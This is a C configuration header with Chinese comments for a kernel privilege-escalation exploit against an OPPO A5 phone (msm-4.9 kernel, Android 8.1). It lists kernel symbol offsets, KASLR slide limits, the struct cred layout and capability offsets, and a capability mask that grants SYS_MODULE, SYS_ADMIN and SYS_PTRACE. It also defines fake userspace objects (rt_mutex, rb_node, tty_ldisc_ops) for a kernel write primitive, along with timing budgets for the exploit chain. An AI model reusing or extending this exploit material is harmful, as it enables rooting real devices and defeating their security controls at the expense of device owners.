/*
 * gl_config.h — 唯一配置入口
 *
 * 这里集中放**所有与设备/内核相关的固定值**：内核符号偏移、cred 布局、
 * cap 掩码、写原语的用户态假对象地址、协议魔数、时间预算、slide 安全阀。
 *
 * 纪律：
 *   · 任何地址/偏移/掩码的改动**只允许在这里改**，.c 里不许再出现魔数。
 *   · 换设备（换内核版本）必须重新标定本文件里的每一项，并同步
 *     skills/references/01-primitive.md、03-chain.md 的实测出处。
 *
 * 目标设备：OPPO A5 / PBBT30 / SDM450 / msm-4.9 / 4.9.82-perf+ / Android 8.1
 */
#ifndef GL_CONFIG_H
#define GL_CONFIG_H

/* ── 版本 ─────────────────────────────────────────────────────────── */
#define GL_VERSION      "2.1.0"

/* ── 内核地址：slide 之外的固定部分 ──────────────────────────────────
 * 运行时 VA = 下面这些常量 + slide（slide 由 slide_scan2 现场读出）。 */
#define GL_PAGE_OFFSET      0xffffffc000000000UL   /* 线性映射基址（=PAGE_OFFSET，39bit） */
#define GL_MEMSTART         0x40000000UL             /* memstart_addr（DT memory start） */
#define GL_LINEAR_BASE      0xffffffc000000000UL   /* 线性映射基址（候选 cred 的段基） */
#define GL_PREP_CREDS_LOW   0xffffff917130f090UL   /* prepare_creds（.text 内低 32 位固定） */
#define GL_TTY_LDISC_LOW    0xffffff88dafad388UL   /* tty_ldiscs[] 数组基址 */

/* slide 安全阀上界：**必须与 slide_scan2 的 8GB 扫描窗一致**。
 * 旧值 4GB（0xffffffff）会把 slide=0x105200000 这类 boot 判成"不合理"直接拒绝，
 * 而扫描窗本来就是为此加到 8GB 的（2026-10-24 实测踩过）。 */
#define GL_SLIDE_MAX        0x200000000UL          /* 8GB */

/* 假 ldisc 占用的槽位（tty_ldiscs[] 里挑一个未用槽） */
#define GL_DISC_IDX         20

/* ── struct cred 布局（kmem_cache cred_jar，实测步距恒为 0xC0）───────── */
#define GL_CRED_STRIDE      0xC0
#define GL_CRED_CAP_INH     40      /* cap_inheritable */
#define GL_CRED_CAP_PERM    48      /* cap_permitted   */
#define GL_CRED_CAP_EFF     56      /* cap_effective   */
#define GL_CRED_CAP_BSET    64      /* cap_bset（exec 时 cap_bprm 会 permitted ∩ bset，必须一起抬） */

/* ── 目标 cap 掩码 = 0x102D30FF ─────────────────────────────────────
 *   bit 0-7  : CHOWN DAC_OVERRIDE DAC_READ_SEARCH FOWNER FSETID KILL SETGID SETUID
 *   bit 12-13: NET_ADMIN NET_RAW
 *   bit 16   : SYS_MODULE
 *   bit 18   : SYS_CHROOT   （app 域 nsenter 进全局 mount ns 的前置）
 *   bit 19   : SYS_PTRACE   （phh su 读 /proc/<peer>/exe 的前置）
 *   bit 21   : SYS_ADMIN    （mount 的前置）
 *   bit 28   : LEASE
 * ★同一掩码同时是写原语的"值"，其页基址必须映射并预触发。 */
/* ★2026-11-01 修正：0x102D30FF 本来就含 bit16(CAP_SYS_MODULE)。
 *   上一版想"再加 SYS_MODULE"于是写成 0x102D30FF + 0x10000 = 0x102E30FF —— 0xD 的低位
 *   本就是 bit16，加法进位把 nibble 推成 0xE(bit17 SYS_RAWIO)、**反而清掉了 bit16**
 *   ⇒ may_init_module() 里 capable(CAP_SYS_MODULE) 恒假 ⇒ finit_module 永远 EPERM。
 *   这正是"OPPO 私有 insmod 钩子"假说的真凶（无 AVC、modules_disabled=0、真模块也 EPERM）。
 *   改回 0x102D30FF 即可；如需 SYS_RAWIO 再或上 0x20000（= 0x102F30FF）。 */
#define GL_CAP_MASK         0x102D30FFUL
#define GL_CAPVAL_PAGE      0x102D3000UL   /* 必须 = GL_CAP_MASK & ~0xFFF（写路径会读 value+0x10） */

/* ── 写原语用的用户态假对象页（同一进程内布局，别随意挪）──────────────
 * 写路径会把 [T, T+0x4000) 每次 MAP_FIXED 重映射成 memfd，所以
 * ops 页必须落在这个区间**之外**，否则内容会被清零（read() 空指针 ⇒ panic）。 */
#define GL_FAKE_T           0x10000000UL    /* 假 rt_mutex / 判据页 */
#define GL_FAKE_P           0x10001000UL    /* 假 rb_node（parent） */
#define GL_FAKE_R           0x10002000UL    /* 零写目标（可观察） */
#define GL_FAKE_Q           0x10003000UL    /* 假黑节点 + put_task 垫片 */
#define GL_OPS_PAGE         0x10005000UL    /* 假 tty_ldisc_ops 页（ldisc 专用） */

/* ── 协议 / 判据魔数 ──────────────────────────────────────────────── */
#define GL_PAGE_SZ          0x1000UL        /* 一页（假对象页大小） */
#define GL_HIT_T0           0x10001UL       /* 子进程执行到 _raw_spin_trylock 的指纹 */
#define GL_PRIO_HI          0x1000          /* 假节点的 rt 优先级（> MAX_RT_PRIO 120 ⇒ 左降） */

/* 值域判定：写原语能接受的值 = {0,1,2,3} ∪ {用户态已映射地址|c} */
#define GL_VAL_SMALL_MAX    0x3UL
#define GL_USERADDR_MAX     0x100000000000UL

/* ── 时间预算（毫秒）───────────────────────────────────────────────
 * 正常一轮 30~80s；坏状态必须能被截断，否则单条链会拖到 10min+。 */
#define GL_WRITE_TIMEOUT_MS     12000   /* 单次写原语上限 */
#define GL_WRITE_POLL_MS        2       /* 父进程轮询指纹间隔 */
#define GL_LDISC_INSTALL_TRIES  12       /* ldisc 安装重试次数 */
#define GL_SCAN_BUDGET_MS       150000  /* 候选扫描总墙钟 */
#define GL_SCAN_CYCLES          3       /* leak→prctl→扫描 循环数 */

#endif /* GL_CONFIG_H */
